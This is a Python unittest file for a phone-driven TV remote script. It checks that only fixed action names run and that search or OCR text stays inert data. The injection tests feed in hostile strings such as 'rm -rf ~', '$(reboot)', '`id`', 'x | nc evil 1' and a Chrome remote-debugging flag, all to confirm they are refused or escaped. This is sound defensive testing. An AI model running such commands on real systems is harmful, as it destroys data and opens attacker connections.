#!/usr/bin/env python3
"""Tests for tv-command.py's fixed-name actions (the CRM /tv phone remote, thread b3bb1cea).

Every action is a constant name; anything else - an extra word, an argument, a shell character -
is refused. Runs anywhere (the X / PulseAudio calls are recorded, never executed).

Run: python test_tv_command.py   (stdlib only)
"""
import importlib.util
import os
import unittest
from pathlib import Path
from urllib.parse import quote, urlsplit, parse_qs

if not hasattr(os, "getuid"):  # Windows test runs
    os.getuid = lambda: 1000

_spec = importlib.util.spec_from_file_location("tv_command", Path(__file__).with_name("tv-command.py"))
tv = importlib.util.module_from_spec(_spec)
_spec.loader.exec_module(tv)


class Recorder:
    def __init__(self):
        self.calls = []

    def __call__(self, *args):
        self.calls.append(args)
        return "12345"


class RemoteActions(unittest.TestCase):
    def setUp(self):
        self.rec = Recorder()
        tv.run = self.rec

    def call(self, action):
        tv.main(action)
        return self.rec.calls

    def test_volume(self):
        self.assertEqual(self.call("volume-up"), [("pactl", "set-sink-volume", "@DEFAULT_SINK@", "+5%")])

    def test_keys(self):
        self.assertEqual(self.call("key-enter"), [("xdotool", "key", "--clearmodifiers", "Return")])
        for name in tv.KEYS:
            self.rec.calls.clear()
            self.assertEqual(self.call(name)[0][:3], ("xdotool", "key", "--clearmodifiers"))

    def test_browser_tab_keys(self):
        # Thread 0f756720: Ctrl+W closes the tab, Ctrl+Page Down = next tab, Ctrl+Page Up = previous tab.
        for name, combo in (("key-close-tab", "ctrl+w"), ("key-next-tab", "ctrl+Page_Down"), ("key-prev-tab", "ctrl+Page_Up")):
            self.rec.calls.clear()
            self.assertEqual(self.call(name), [("xdotool", "key", "--clearmodifiers", combo)])

    def test_mouse(self):
        self.assertEqual(self.call("mouse-left-far"), [("xdotool", "mousemove_relative", "--", "-300", "0")])

    def test_aimed_clicks_land_on_spot_then_restore_cursor(self):
        replies = {"getdisplaygeometry": "1920 1080", "getmouselocation": "X=100 Y=200 SCREEN=0 WINDOW=5"}

        def fake(*args):
            self.rec.calls.append(args)
            return replies.get(args[1], "")
        tv.run = fake
        real_sleep = tv.time.sleep
        tv.time.sleep = lambda s: self.rec.calls.append(("sleep", s))
        try:
            double = ("xdotool", "click", "--repeat", "2", "--delay", "80", "1")
            home = ("xdotool", "mousemove", "100", "200")
            acts = lambda: [c for c in self.rec.calls if c[0] == "sleep" or c[1] in ("mousemove", "click")]

            self.call("double-click")
            self.assertEqual(acts(), [("xdotool", "mousemove", "960", "540"), double, home])
            self.rec.calls.clear()
            self.call("double-double-click")
            self.assertEqual(acts(), [("xdotool", "mousemove", "960", "540"), double, ("sleep", 0.4), double, home])
            self.rec.calls.clear()
            self.call("skip-intro")
            self.assertEqual(acts(), [("xdotool", "mousemove", "1848", "992"), ("xdotool", "click", "1"), home])
            # Long press on Skip intro (thread 61c43180): same x, distance to the bottom edge halved (88 -> 44 px).
            self.rec.calls.clear()
            self.call("skip-intro-low")
            self.assertEqual(acts(), [("xdotool", "mousemove", "1848", "1036"), ("xdotool", "click", "1"), home])
            self.rec.calls.clear()
            self.call("skip-intro-high")
            self.assertEqual(acts(), [("xdotool", "mousemove", "1848", "948"), ("xdotool", "click", "1"), home])
        finally:
            tv.time.sleep = real_sleep

    def test_exit_fullscreen(self):
        calls = self.call("exit-fullscreen")
        self.assertEqual(calls[-1], ("wmctrl", "-ir", hex(12345), "-b", "remove,fullscreen"))

    def test_anything_but_a_fixed_name_is_refused(self):
        for bad in ("mouse-up 999", "key-up; rm -rf ~", "volume-up 100%", "type hello", "", "open-firefox"):
            with self.assertRaises(RuntimeError, msg=bad):
                tv.main(bad)
        self.assertEqual(self.rec.calls, [])


# AGENTIC SEARCH injection safety (personal-CRM thread 6446f671), moved here from MintTV_Setup tv-agent/.
def token(words):
    """What the PC tray sends: .NET Uri.EscapeDataString = RFC 3986 unreserved kept, rest %XX."""
    return quote(words, safe="-._~")


class ParseQuery(unittest.TestCase):
    def test_round_trip(self):
        for words in ["lofi", "weather Tbilisi", "Ночь дурака", "a&b=c#d?e/f", "it's \"quoted\""]:
            self.assertEqual(tv.parse_query(token(words)), words)

    def test_shell_and_option_text_stays_data(self):
        hostile = ["$(reboot)", "`id`; rm -rf ~", "--remote-debugging-port=9222", "x | nc evil 1",
                   "https://evil.example/", "stremio:///detail/x"]
        for words in hostile:
            self.assertEqual(tv.parse_query(token(words)), words)
            for url in (tv.chrome_search_url(words), tv.youtube_results_url(words)):
                parts = urlsplit(url)
                self.assertIn(parts.netloc, {"www.google.com", "www.youtube.com"})
                self.assertEqual(list(parse_qs(parts.query).values()), [[words]])
            self.assertTrue(tv.stremio_search_url(words).startswith("stremio:///search?search="))
            self.assertNotIn(" ", tv.stremio_search_url(words))

    def test_rejects_raw_or_broken_tokens(self):
        for bad in ["", "two words", "a;b", "a$b", "%ZZ", "%ff%fe", "%07bell", "%00", "%20%20", "x" * 1801,
                    token("y" * (tv.MAX_QUERY + 1))]:
            with self.assertRaises(RuntimeError, msg=bad):
                tv.parse_query(bad)

    def test_whitespace_collapses(self):
        self.assertEqual(tv.parse_query(token("  lofi \t hip  hop ")), "lofi hip hop")
        self.assertEqual(tv.parse_query("%0Arm%0D%0Ax"), "rm x")  # a newline is a space, never a second command

    def test_only_known_search_actions(self):
        self.assertEqual(tv.SEARCH_ACTIONS, {"youtube-search-play", "stremio-search", "chrome-search"})


class ServeSession(unittest.TestCase):
    """`serve` (feedback 0c50807b): one SSH session, one stdin line per press, same allow-list."""

    def setUp(self):
        self.rec = Recorder()
        tv.run = self.rec
        tv.log_call = lambda *a: None

    def test_allowed_action_runs_and_answers_ok(self):
        code, out = tv.handle("click")
        self.assertEqual(code, 0)
        self.assertTrue(out.endswith("ok"))
        self.assertIn(("xdotool", "click", "1"), self.rec.calls)

    def test_unknown_or_injected_action_is_refused(self):
        for bad in ("rm -rf ~", "click; reboot", "serve", "open-calculator"):
            code, _ = tv.handle(bad)
            self.assertEqual(code, 1, bad)
        self.assertEqual(self.rec.calls, [])

    def test_request_ids_are_plain(self):
        self.assertTrue(tv.REQUEST_ID.fullmatch("3f2a-01"))
        self.assertIsNone(tv.REQUEST_ID.fullmatch("1;ls"))


def _tsv(*lines):
    """A tesseract TSV with level-5 word rows: lines = [[(word, left, top, w, h), ...], ...]."""
    rows = ["level\tpage_num\tblock_num\tpar_num\tline_num\tword_num\tleft\ttop\twidth\theight\tconf\ttext"]
    for n, words in enumerate(lines, 1):
        for i, (word, left, top, w, h) in enumerate(words, 1):
            rows.append(f"5\t1\t1\t1\t{n}\t{i}\t{left}\t{top}\t{w}\t{h}\t91.5\t{word}")
    return "\n".join(rows)


class ClickTextTest(unittest.TestCase):
    """Threads 9395a72d + e2bf8a93: one-frame OCR, click the words he typed or a preset's aliases."""

    def test_norm_folds_case_yo_and_punctuation(self):
        self.assertEqual(tv.norm_text("  Следующая СЕРИЯ! "), "следующая серия")
        self.assertEqual(tv.norm_text("Ещё"), "еще")
        self.assertEqual(tv.norm_text("Skip Intro >"), "skip intro")

    def test_finds_a_phrase_on_one_line_and_boxes_it(self):
        lines = tv.ocr_words(_tsv([("Episode", 10, 10, 80, 20), ("3", 95, 10, 10, 20)],
                                  [("Следующая", 1500, 900, 120, 30), ("серия", 1630, 900, 70, 30)]))
        self.assertEqual(tv.find_text(lines, "следующая серия"), (1500, 900, 200, 30))
        self.assertIsNone(tv.find_text(lines, "пропустить заставку"))

    def test_close_ocr_reading_still_matches(self):
        lines = tv.ocr_words(_tsv([("Skip", 1700, 950, 50, 24), ("lntro", 1755, 950, 60, 24)]))
        self.assertEqual(tv.find_text(lines, "skip intro"), (1700, 950, 115, 24))

    def test_low_confidence_and_empty_words_are_ignored(self):
        tsv = _tsv([("Resume", 100, 100, 90, 30)]).replace("91.5", "12")
        self.assertIsNone(tv.find_text(tv.ocr_words(tsv), "resume"))

    def test_presets_try_specific_aliases_first(self):
        for name, aliases in tv.TEXT_PRESETS.items():
            self.assertTrue(name.startswith("click-"))
            lens = [len(a.split()) for a in aliases]
            self.assertEqual(lens[0], max(lens), name)
        self.assertIn("пропустить заставку", tv.TEXT_PRESETS["click-skip-intro"])
        self.assertIn("продолжить просмотр", tv.TEXT_PRESETS["click-continue-watching"])

    def test_main_routes_custom_text_and_presets(self):
        seen = []
        original = tv.click_text
        tv.click_text = lambda c: seen.append(tuple(c)) or 0
        try:
            tv.main("click-text " + quote("Продолжить просмотр", safe=""))
            tv.main("click-next-episode")
        finally:
            tv.click_text = original
        self.assertEqual(seen[0], ("Продолжить просмотр",))
        self.assertEqual(seen[1], tv.TEXT_PRESETS["click-next-episode"])

    def test_typed_text_must_be_a_clean_token(self):
        for bad in ("click-text rm -rf", "click-text ", "click-text a%ZZ"):
            with self.assertRaises(RuntimeError):
                tv.main(bad)


if __name__ == "__main__":
    unittest.main()
